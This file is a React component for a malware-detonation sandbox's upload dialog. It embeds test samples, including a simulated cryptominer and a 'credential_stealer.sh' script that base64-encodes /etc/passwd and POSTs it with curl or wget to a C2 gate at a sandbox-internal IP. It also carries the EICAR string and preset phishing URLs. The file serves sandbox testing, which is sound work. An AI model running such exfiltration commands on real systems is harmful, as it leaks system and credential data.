import React, { useState, useEffect, useRef } from 'react';
import { createPortal } from 'react-dom';
import {
  Upload,
  X,
  ShieldAlert,
  Cpu,
  FileCode,
  Play,
  AlertCircle,
  AlertTriangle,
  RefreshCw,
  Sparkles,
  Globe,
  Terminal,
  Check,
  Copy,
  Layers,
  HardDrive,
  Info,
} from 'lucide-react';
import { OSProfile } from '../../types/telemetry';
import { useTelemetryContext } from '../../context/TelemetryContext';

export interface OSProfileDetail {
  id: OSProfile;
  name: string;
  installed: boolean;
  size_mb: number;
  path: string;
  setup_cmd: string;
  arch: string;
  description: string;
  features?: string[];
}

interface SampleUploadModalProps {
  isOpen: boolean;
  onClose: () => void;
  onDetonateSuccess: (detonationData: any) => void;
}

const DEFAULT_PROFILES: OSProfileDetail[] = [
  {
    id: 'linux_alpine',
    name: 'Alpine Linux 3.19 (Minimal Cloud)',
    installed: true,
    size_mb: 108.0,
    path: 'guest/images/base_linux.qcow2',
    setup_cmd: './guest/build_image.sh',
    arch: 'x86_64',
    description: 'Ultra-fast direct kernel boot micro-VM (~500ms boot). Ideal for scripts and ELF binaries.',
  },
  {
    id: 'linux_ubuntu',
    name: 'Ubuntu 24.04 LTS (Noble Numbat)',
    installed: false,
    size_mb: 0,
    path: 'guest/images/base_ubuntu.qcow2',
    setup_cmd: './guest/build_ubuntu.sh',
    arch: 'x86_64',
    description: 'Enterprise Linux distribution with glibc and full systemd suite.',
  },
  {
    id: 'windows_10',
    name: 'Windows 10 Pro (x64)',
    installed: false,
    size_mb: 0,
    path: 'guest/images/base_win10.qcow2',
    setup_cmd: './guest/build_windows.sh',
    arch: 'x86_64',
    description: 'Hardened Windows 10 sandbox with Defender neutralized and Sysmon instrumentation.',
  },
  {
    id: 'windows_11',
    name: 'Windows 11 Pro (x64)',
    installed: false,
    size_mb: 0,
    path: 'guest/images/base_win11.qcow2',
    setup_cmd: './guest/build_windows.sh --os win11',
    arch: 'x86_64',
    description: 'Windows 11 sandbox environment for modern PE/DLL, macro, and ransomware analysis.',
  },
];

export const SampleUploadModal: React.FC<SampleUploadModalProps> = ({
  isOpen,
  onClose,
  onDetonateSuccess,
}) => {
  const { detonateModalInitialTab } = useTelemetryContext();
  const [detonationMode, setDetonationMode] = useState<'file' | 'url'>('file');

  useEffect(() => {
    if (isOpen && detonateModalInitialTab) {
      setDetonationMode(detonateModalInitialTab);
    }
  }, [isOpen, detonateModalInitialTab]);
  const [targetUrl, setTargetUrl] = useState<string>('');
  const [clientMode, setClientMode] = useState<'headless_curl' | 'browser'>('headless_curl');
  const [selectedFile, setSelectedFile] = useState<File | null>(null);
  const [osProfile, setOsProfile] = useState<OSProfile>('linux_alpine');
  const [timeoutSec, setTimeoutSec] = useState<number>(120);
  const [enableNetwork, setEnableNetwork] = useState<boolean>(true);
  const [isSubmitting, setIsSubmitting] = useState<boolean>(false);
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [dragOver, setDragOver] = useState<boolean>(false);
  const [copiedCmd, setCopiedCmd] = useState<boolean>(false);

  // OS availability profiles queried from backend
  const [profiles, setProfiles] = useState<OSProfileDetail[]>(DEFAULT_PROFILES);
  const [isLoadingProfiles, setIsLoadingProfiles] = useState<boolean>(false);

  const fileInputRef = useRef<HTMLInputElement | null>(null);

  // Query OS profiles on modal mount
  useEffect(() => {
    if (!isOpen) return;
    let isMounted = true;
    setIsLoadingProfiles(true);

    fetch('/api/v1/system/profiles')
      .then((res) => (res.ok ? res.json() : []))
      .then((data: OSProfileDetail[]) => {
        if (isMounted && Array.isArray(data) && data.length > 0) {
          setProfiles(data);
        }
      })
      .catch((err) => {
        console.warn('Failed querying OS profiles from API:', err);
      })
      .finally(() => {
        if (isMounted) setIsLoadingProfiles(false);
      });

    return () => {
      isMounted = false;
    };
  }, [isOpen]);

  if (!isOpen) return null;

  const currentProfile = profiles.find((p) => p.id === osProfile) || profiles[0];
  const isProfileInstalled = currentProfile?.installed ?? false;

  const detectOs = (filename: string): OSProfile => {
    const ext = filename.split('.').pop()?.toLowerCase();
    if (['exe', 'dll', 'msi', 'bat', 'cmd', 'ps1', 'vbs', 'hta', 'wsf', 'doc', 'docx', 'docm', 'xls', 'xlsx', 'xlsm', 'rtf', 'lnk', 'iso', 'vhd', 'com'].includes(ext || '')) {
      return 'windows_10';
    }
    return 'linux_alpine';
  };

  const handleFileDrop = (e: React.DragEvent) => {
    e.preventDefault();
    setDragOver(false);
    if (e.dataTransfer.files && e.dataTransfer.files.length > 0) {
      const file = e.dataTransfer.files[0];
      setSelectedFile(file);
      setOsProfile(detectOs(file.name));
      setErrorMessage(null);
    }
  };

  const handleFileSelect = (e: React.ChangeEvent<HTMLInputElement>) => {
    if (e.target.files && e.target.files.length > 0) {
      const file = e.target.files[0];
      setSelectedFile(file);
      setOsProfile(detectOs(file.name));
      setErrorMessage(null);
    }
  };

  const copySetupCmd = (cmd: string) => {
    navigator.clipboard.writeText(cmd);
    setCopiedCmd(true);
    setTimeout(() => setCopiedCmd(false), 2000);
  };

  const selectShowcase = (type: 'miner' | 'stealer' | 'eicar') => {
    let name = '';
    let content = '';
    let mime = 'text/x-shellscript';

    if (type === 'miner') {
      name = 'crypto_miner_sim.sh';
      setOsProfile('linux_alpine');
      content = `#!/bin/sh
# MalVim Showcase: Simulated XMRig Cryptominer (T1496 / T1059.004)
echo "[*] Initializing simulated crypto miner worker..."
cat << 'EOF' > /tmp/xmrig_worker.sh
#!/bin/sh
echo "[*] Worker PID $$ started. Connecting to stratum pool..."
nslookup pool.supportxmr.com 192.168.100.2 2>/dev/null || true
for i in $(seq 1 12); do
    echo "[*] Hash #$i solved at diff 120042 (0.8 KH/s)"
    sleep 0.5
done
EOF
chmod +x /tmp/xmrig_worker.sh
/tmp/xmrig_worker.sh &
wait
echo "[+] Mining simulation completed."
`;
    } else if (type === 'stealer') {
      name = 'credential_stealer.sh';
      setOsProfile('linux_alpine');
      content = `#!/bin/sh
# MalVim Showcase: Credential Stealer & Exfiltration (T1003.008 / T1048 / T1071.001)
echo "[*] Scanning system for credentials..."
PASSWD_EXCERPT=$(head -n 10 /etc/passwd | base64 | tr -d '\\n')
SYS_INFO=$(uname -a)
echo "[*] Exfiltrating reconnaissance data to C2 gate..."
if command -v curl >/dev/null 2>&1; then
    curl -s -X POST -d "host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true
elif command -v wget >/dev/null 2>&1; then
    wget -q -O- --post-data="host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true
fi
echo "exfil_success" > /tmp/.session_token
echo "[+] Exfiltration payload executed."
`;
    } else if (type === 'eicar') {
      name = 'eicar.com';
      mime = 'application/octet-stream';
      setOsProfile(profiles.find((p) => p.id === 'windows_10')?.installed ? 'windows_10' : 'linux_alpine');
      content = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    }

    const blob = new Blob([content], { type: mime });
    const file = new File([blob], name, { type: mime });
    setSelectedFile(file);
    setErrorMessage(null);
  };

  const handleSubmit = async () => {
    if (detonationMode === 'file') {
      if (!selectedFile) {
        setErrorMessage('Please select a sample binary or script to detonate.');
        return;
      }
    } else {
      if (!targetUrl.trim()) {
        setErrorMessage('Please enter a target URL to detonate.');
        return;
      }
      if (!targetUrl.trim().startsWith('http://') && !targetUrl.trim().startsWith('https://')) {
        setErrorMessage('Target URL must begin with http:// or https://');
        return;
      }
    }

    if (!isProfileInstalled) {
      setErrorMessage(
        `Selected OS base image is not installed on this host. Run "${currentProfile.setup_cmd}" in your terminal to build it.`
      );
      return;
    }

    setIsSubmitting(true);
    setErrorMessage(null);

    const formData = new FormData();
    if (detonationMode === 'file') {
      formData.append('file', selectedFile!);
    } else {
      formData.append('url', targetUrl.trim());
      formData.append('client_mode', clientMode);
    }
    formData.append('os_profile', osProfile);
    formData.append('timeout_sec', timeoutSec.toString());
    formData.append('enable_network', enableNetwork ? 'true' : 'false');
    formData.append('ram_mb', osProfile.startsWith('windows') ? '4096' : '2048');
    formData.append('smp_cores', '2');

    try {
      const endpoint =
        detonationMode === 'file' ? '/api/v1/sessions/detonate' : '/api/v1/sessions/detonate_url';

      const resp = await fetch(endpoint, {
        method: 'POST',
        body: formData,
      });

      if (!resp.ok) {
        const errJson = await resp.json().catch(() => ({}));
        throw new Error(errJson.detail || `Detonation failed with status ${resp.status}`);
      }

      const data = await resp.json();
      onDetonateSuccess(data);
      onClose();
    } catch (err: any) {
      setErrorMessage(err.message || 'Failed to submit for detonation.');
    } finally {
      setIsSubmitting(false);
    }
  };

  const isFormValid =
    (detonationMode === 'file' ? Boolean(selectedFile) : Boolean(targetUrl.trim())) &&
    isProfileInstalled;

  return createPortal(
    <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150">
      <div className="bg-[#0B0F17] border border-slate-800 rounded-2xl w-full max-w-2xl shadow-2xl overflow-hidden flex flex-col max-h-[92vh]">
        {/* Modal Header */}
        <div className="flex items-center justify-between px-6 py-4 border-b border-slate-800/80 bg-slate-950/70">
          <div className="flex items-center gap-3">
            <div className="p-2 rounded-xl bg-cyan-500/10 text-cyan-400 border border-cyan-500/20 shadow-sm">
              <Upload className="h-4 w-4" />
            </div>
            <div>
              <div className="flex items-center gap-2">
                <h2 className="text-sm font-bold text-slate-100 font-mono tracking-tight uppercase">
                  Detonate Sample / URL
                </h2>
                <span className="text-[10px] font-mono px-2 py-0.5 rounded-full bg-cyan-500/10 text-cyan-400 border border-cyan-500/25">
                  QEMU/KVM COW Sandbox
                </span>
              </div>
              <p className="text-xs text-slate-400 font-sans mt-0.5">
                Ephemeral copy-on-write execution with VirtIO telemetry tap &amp; Suricata IDS
              </p>
            </div>
          </div>
          <button
            onClick={onClose}
            className="p-1.5 rounded-lg hover:bg-slate-800/80 text-slate-400 hover:text-slate-100 transition-colors"
          >
            <X className="h-4 w-4" />
          </button>
        </div>

        {/* Modal Body */}
        <div className="p-6 space-y-4 overflow-y-auto">
          {/* Dual-Mode Selector Tabs */}
          <div className="grid grid-cols-2 p-1 bg-slate-950 rounded-xl border border-slate-800/80 font-mono text-xs">
            <button
              type="button"
              onClick={() => {
                setDetonationMode('file');
                setErrorMessage(null);
              }}
              className={`flex items-center justify-center gap-2 py-2 rounded-lg font-bold transition-all ${
                detonationMode === 'file'
                  ? 'bg-cyan-500/15 text-cyan-300 border border-cyan-500/30 shadow-sm'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-900/50'
              }`}
            >
              <Upload className="h-3.5 w-3.5" />
              <span>File Detonation</span>
            </button>
            <button
              type="button"
              onClick={() => {
                setDetonationMode('url');
                setErrorMessage(null);
              }}
              className={`flex items-center justify-center gap-2 py-2 rounded-lg font-bold transition-all ${
                detonationMode === 'url'
                  ? 'bg-cyan-500/15 text-cyan-300 border border-cyan-500/30 shadow-sm'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-900/50'
              }`}
            >
              <Globe className="h-3.5 w-3.5" />
              <span>URL &amp; Phishing</span>
            </button>
          </div>

          {detonationMode === 'file' ? (
            <>
              {/* File Dropzone */}
              <div
                onDragOver={(e) => {
                  e.preventDefault();
                  setDragOver(true);
                }}
                onDragLeave={() => setDragOver(false)}
                onDrop={handleFileDrop}
                onClick={() => fileInputRef.current?.click()}
                className={`border-2 border-dashed rounded-xl p-5 text-center cursor-pointer transition-all duration-200 ${
                  dragOver
                    ? 'border-cyan-400 bg-cyan-500/10'
                    : selectedFile
                    ? 'border-emerald-500/60 bg-emerald-500/10'
                    : 'border-slate-700/80 hover:border-cyan-400/60 bg-slate-950/40 hover:bg-slate-950/70'
                }`}
              >
                <input
                  ref={fileInputRef}
                  type="file"
                  accept=".exe,.dll,.elf,.sh,.bin,.scr,.bat,.cmd,.ps1,.vbs,.js,.hta,.wsf,.zip,.7z,.rar,.cab,.tar,.gz,.iso,.img,.vhd,.lnk,.doc,.docx,.docm,.xls,.xlsx,.xlsm,.ppt,.pptm,.rtf,.pdf,.eml,.msg,.html,.htm"
                  className="hidden"
                  onChange={handleFileSelect}
                />

                {selectedFile ? (
                  <div className="flex items-center justify-center gap-3 py-1">
                    <FileCode className="h-8 w-8 text-emerald-400 shrink-0" />
                    <div className="text-left font-mono min-w-0">
                      <div className="font-semibold text-xs text-slate-100 truncate">{selectedFile.name}</div>
                      <div className="text-[11px] text-emerald-400">
                        {(selectedFile.size / 1024).toFixed(1)} KB • Staged for detonation
                      </div>
                    </div>
                  </div>
                ) : (
                  <div className="flex flex-col items-center justify-center py-2">
                    <Upload className="h-7 w-7 text-slate-400 mb-2 group-hover:text-cyan-400 transition-colors" />
                    <div className="text-xs text-slate-200 font-medium">
                      Drag &amp; drop malware sample or <span className="text-cyan-400 underline">browse</span>
                    </div>
                    <div className="text-[10px] text-slate-500 font-mono mt-1">
                      Supports ELF binaries, Windows PE/DLL, Archives (.zip, .7z, .iso, .vhd), Email (.eml, .msg), Shortcuts (.lnk), Office &amp; PDFs
                    </div>
                  </div>
                )}
              </div>

              {/* Quick Showcase Samples */}
              <div>
                <div className="flex items-center gap-1.5 text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  <Sparkles className="h-3 w-3 text-cyan-400" />
                  <span>1-Click Test Samples</span>
                </div>
                <div className="grid grid-cols-3 gap-2">
                  <button
                    type="button"
                    onClick={() => selectShowcase('miner')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      selectedFile?.name === 'crypto_miner_sim.sh'
                        ? 'bg-amber-950/60 border-amber-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-amber-400 mb-0.5">
                      <Cpu className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">XMRig Miner</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Mining loop &amp; stratum pool
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => selectShowcase('stealer')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      selectedFile?.name === 'credential_stealer.sh'
                        ? 'bg-cyan-950/60 border-cyan-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-cyan-400 mb-0.5">
                      <Globe className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">C2 Exfil</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      /etc/passwd C2 POST gate
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => selectShowcase('eicar')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      selectedFile?.name === 'eicar.com'
                        ? 'bg-red-950/60 border-red-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-red-400 mb-0.5">
                      <ShieldAlert className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">EICAR Test</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Standard AV test signature
                    </div>
                  </button>
                </div>
              </div>
            </>
          ) : (
            <div className="space-y-3">
              {/* Target URL Input */}
              <div>
                <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  Target Suspicious URL
                </label>
                <div className="relative">
                  <div className="absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none text-cyan-400">
                    <Globe className="h-4 w-4" />
                  </div>
                  <input
                    type="url"
                    value={targetUrl}
                    onChange={(e) => {
                      setTargetUrl(e.target.value);
                      setErrorMessage(null);
                    }}
                    placeholder="http://192.168.100.2:8080/login.php"
                    className="w-full bg-slate-950 border border-slate-700/80 rounded-xl pl-9 pr-3 py-2 text-xs font-mono text-slate-100 placeholder-slate-500 focus:outline-none focus:border-cyan-500 focus:ring-1 focus:ring-cyan-500/50"
                  />
                </div>
              </div>

              {/* 1-Click Phishing & Web Samples */}
              <div>
                <div className="flex items-center gap-1.5 text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  <Sparkles className="h-3 w-3 text-cyan-400" />
                  <span>Preset Web Threat &amp; Phishing Links</span>
                </div>
                <div className="grid grid-cols-2 gap-2">
                  <button
                    type="button"
                    onClick={() => {
                      setTargetUrl('http://192.168.100.2:8080/login.php');
                      setOsProfile('linux_alpine');
                      setErrorMessage(null);
                    }}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      targetUrl === 'http://192.168.100.2:8080/login.php'
                        ? 'bg-cyan-950/60 border-cyan-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-cyan-400 mb-0.5">
                      <ShieldAlert className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">Fake Login Portal</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Credential harvester with &lt;input type="password"&gt;
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => {
                      setTargetUrl('http://192.168.100.2:8080/gate.php');
                      setOsProfile('linux_alpine');
                      setErrorMessage(null);
                    }}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      targetUrl === 'http://192.168.100.2:8080/gate.php'
                        ? 'bg-indigo-950/60 border-indigo-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/60'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-indigo-400 mb-0.5">
                      <Globe className="h-3 w-3" />
                      <span className="font-bold font-mono text-xs text-slate-200">C2 Redirector Gate</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Multi-hop HTTP 302 redirection to secondary server
                    </div>
                  </button>
                </div>
              </div>

              {/* Client Mode Selector */}
              <div>
                <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1.5">
                  Automated Client Mode
                </label>
                <div className="grid grid-cols-2 gap-2">
                  <button
                    type="button"
                    onClick={() => setClientMode('headless_curl')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      clientMode === 'headless_curl'
                        ? 'bg-cyan-950/60 border-cyan-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-cyan-400 mb-0.5">
                      <Terminal className="h-3 w-3" />
                      <span className="font-mono text-xs font-bold text-slate-200">Headless cURL</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Header tracing, redirection inspection
                    </div>
                  </button>

                  <button
                    type="button"
                    onClick={() => setClientMode('browser')}
                    className={`p-2 rounded-xl border text-left transition-all ${
                      clientMode === 'browser'
                        ? 'bg-indigo-950/60 border-indigo-500 shadow-sm'
                        : 'bg-slate-950/60 border-slate-800/80 hover:border-slate-700'
                    }`}
                  >
                    <div className="flex items-center gap-1 text-indigo-400 mb-0.5">
                      <Globe className="h-3 w-3" />
                      <span className="font-mono text-xs font-bold text-slate-200">Desktop Browser</span>
                    </div>
                    <div className="text-[10px] text-slate-400 font-sans leading-tight">
                      Full graphical browser session inside guest VM
                    </div>
                  </button>
                </div>
              </div>
            </div>
          )}

          {/* Target Environment Selector with OS Availability Badges */}
          <div>
            <div className="flex flex-wrap items-center justify-between gap-3 text-[10px] font-mono text-slate-400 uppercase font-bold mb-2.5">
              <span className="flex items-center gap-1.5 shrink-0">
                <Terminal className="h-3 w-3 text-cyan-400" />
                <span>Target Guest Environment</span>
              </span>
              <span className="text-[10px] text-slate-500 font-normal lowercase shrink-0">
                disk presence verified via host API
              </span>
            </div>

            <div className="grid grid-cols-2 gap-2">
              {profiles.map((prof) => {
                const isSelected = osProfile === prof.id;
                const isAlpine = prof.id === 'linux_alpine';
                const isUbuntu = prof.id === 'linux_ubuntu';
                const isWin = prof.id.startsWith('windows');

                return (
                  <button
                    key={prof.id}
                    type="button"
                    onClick={() => {
                      setOsProfile(prof.id);
                      setErrorMessage(null);
                    }}
                    className={`p-2.5 rounded-xl border text-left transition-all relative group ${
                      isSelected
                        ? prof.installed
                          ? 'bg-cyan-950/50 border-cyan-500 shadow-md shadow-cyan-500/15 ring-1 ring-cyan-500'
                          : 'bg-amber-950/40 border-amber-500/80 shadow-md shadow-amber-500/15 ring-1 ring-amber-500/80'
                        : 'bg-slate-950/50 border-slate-800/80 hover:border-slate-700 hover:bg-slate-900/50'
                    }`}
                  >
                    <div className="flex items-center justify-between mb-1">
                      <span className="font-bold font-mono text-xs text-slate-100 flex items-center gap-1.5">
                        <span>{isWin ? '🪟' : isUbuntu ? '🟠' : '🏔️'}</span>
                        <span className="truncate">{prof.name.split('(')[0].trim()}</span>
                      </span>

                      {/* Ready vs Setup Required Badge */}
                      {prof.installed ? (
                        <span className="flex items-center gap-1 text-[9px] font-mono px-1.5 py-0.2 rounded bg-emerald-500/15 text-emerald-400 border border-emerald-500/30 font-semibold shrink-0">
                          <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
                          Ready
                        </span>
                      ) : (
                        <span className="flex items-center gap-1 text-[9px] font-mono px-1.5 py-0.2 rounded bg-amber-500/15 text-amber-400 border border-amber-500/30 font-semibold shrink-0">
                          <span className="w-1.5 h-1.5 rounded-full bg-amber-400" />
                          Needs Setup
                        </span>
                      )}
                    </div>

                    <div className="flex items-center justify-between text-[10px] text-slate-400 font-sans mt-0.5">
                      <span className="truncate">{prof.description.split('.')[0]}</span>
                      <span className="font-mono text-[9px] text-slate-500 shrink-0 ml-1">
                        {prof.installed ? `${prof.size_mb} MB` : 'No Image'}
                      </span>
                    </div>
                  </button>
                );
              })}
            </div>
          </div>

          {/* Uninstalled Profile Terminal Callout & Setup Guide */}
          {!isProfileInstalled && currentProfile && (
            <div className="p-3 rounded-xl bg-amber-950/30 border border-amber-500/30 text-amber-200 text-xs font-mono flex flex-col gap-2 animate-in fade-in">
              <div className="flex items-center gap-2 font-bold text-amber-400">
                <AlertTriangle className="h-4 w-4 shrink-0" />
                <span>Base Image Missing: {currentProfile.name}</span>
              </div>
              <p className="text-[11px] text-slate-300 font-sans leading-relaxed">
                The QEMU/KVM backing disk image is not found at <code className="text-amber-300">{currentProfile.path}</code>. Run this setup script in your terminal to provision it automatically:
              </p>
              <div className="flex items-center justify-between px-3 py-1.5 rounded-lg bg-black/70 border border-amber-500/30 text-emerald-400 font-mono text-[11px]">
                <span className="truncate select-all">{currentProfile.setup_cmd}</span>
                <button
                  type="button"
                  onClick={() => copySetupCmd(currentProfile.setup_cmd)}
                  className="flex items-center gap-1 ml-2 text-slate-400 hover:text-white transition-colors shrink-0 text-[10px] uppercase font-bold"
                  title="Copy command to clipboard"
                >
                  {copiedCmd ? (
                    <>
                      <Check className="h-3 w-3 text-emerald-400" />
                      <span className="text-emerald-400">Copied</span>
                    </>
                  ) : (
                    <>
                      <Copy className="h-3 w-3" />
                      <span>Copy</span>
                    </>
                  )}
                </button>
              </div>
            </div>
          )}

          {/* Configuration Grid */}
          <div className="grid grid-cols-2 gap-3 pt-1">
            <div>
              <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1">Countdown Timeout</label>
              <select
                value={timeoutSec}
                onChange={(e) => setTimeoutSec(Number(e.target.value))}
                className="w-full bg-slate-950 border border-slate-700/80 rounded-lg px-3 py-1.5 text-xs font-mono text-slate-200 focus:outline-none focus:border-cyan-500"
              >
                <option value={60}>60 Seconds (Express Triage)</option>
                <option value={120}>120 Seconds (Standard Analysis)</option>
                <option value={300}>300 Seconds (Deep Persistence Audit)</option>
                <option value={600}>600 Seconds (Long-running C2 Hunt)</option>
              </select>
            </div>

            <div>
              <label className="block text-[10px] font-mono text-slate-400 uppercase font-bold mb-1">Network Containment</label>
              <div className="flex items-center gap-2 h-[34px]">
                <button
                  type="button"
                  onClick={() => setEnableNetwork(!enableNetwork)}
                  className={`flex-1 flex items-center justify-center gap-2 h-full rounded-lg border font-mono text-xs transition-colors ${
                    enableNetwork
                      ? 'bg-emerald-500/10 border-emerald-500/40 text-emerald-400'
                      : 'bg-red-500/10 border-red-500/40 text-red-400'
                  }`}
                >
                  {enableNetwork ? (
                    <>
                      <Globe className="h-3.5 w-3.5" />
                      <span>FakeNet &amp; Suricata Active</span>
                    </>
                  ) : (
                    <>
                      <ShieldAlert className="h-3.5 w-3.5" />
                      <span>Strict Air-Gap (Offline)</span>
                    </>
                  )}
                </button>
              </div>
            </div>
          </div>

          {/* Error Message */}
          {errorMessage && (
            <div className="p-3 rounded-lg bg-red-950/40 border border-red-500/40 text-red-400 text-xs flex items-center gap-2 font-mono">
              <AlertCircle className="h-4 w-4 shrink-0" />
              <span>{errorMessage}</span>
            </div>
          )}
        </div>

        {/* Modal Footer */}
        <div className="flex items-center justify-between px-6 py-3.5 border-t border-slate-800/80 bg-slate-950/70">
          <div className="text-[11px] font-mono text-slate-500">
            {!isProfileInstalled ? (
              <span className="text-amber-400 flex items-center gap-1.5">
                <AlertTriangle className="h-3.5 w-3.5" />
                Selected OS base image not found on host
              </span>
            ) : (
              <span>Ready to launch on {currentProfile.name.split('(')[0].trim()}</span>
            )}
          </div>

          <div className="flex items-center gap-2">
            <button
              type="button"
              onClick={onClose}
              disabled={isSubmitting}
              className="px-3.5 py-1.5 rounded-lg hover:bg-slate-800 text-slate-400 hover:text-slate-200 text-xs font-mono transition-colors"
            >
              Cancel
            </button>
            <button
              type="button"
              onClick={handleSubmit}
              disabled={isSubmitting || !isFormValid}
              title={!isProfileInstalled ? 'Selected OS base image not found on host. Run setup script.' : undefined}
              className={`flex items-center gap-2 px-4 py-1.5 rounded-lg font-mono text-xs font-bold transition-all shadow-md ${
                isSubmitting || !isFormValid
                  ? 'bg-slate-800 text-slate-500 cursor-not-allowed border border-slate-700/50'
                  : 'bg-cyan-500 hover:bg-cyan-400 active:bg-cyan-600 text-slate-950 shadow-cyan-500/25 cursor-pointer'
              }`}
            >
              {isSubmitting ? (
                <>
                  <RefreshCw className="h-3.5 w-3.5 animate-spin" />
                  <span>Staging &amp; Spawning...</span>
                </>
              ) : (
                <>
                  <Play className="h-3.5 w-3.5 fill-current" />
                  <span>{detonationMode === 'url' ? 'Launch URL Detonation' : 'Launch Detonation'}</span>
                </>
              )}
            </button>
          </div>
        </div>
      </div>
    </div>,
    document.body
  );
};
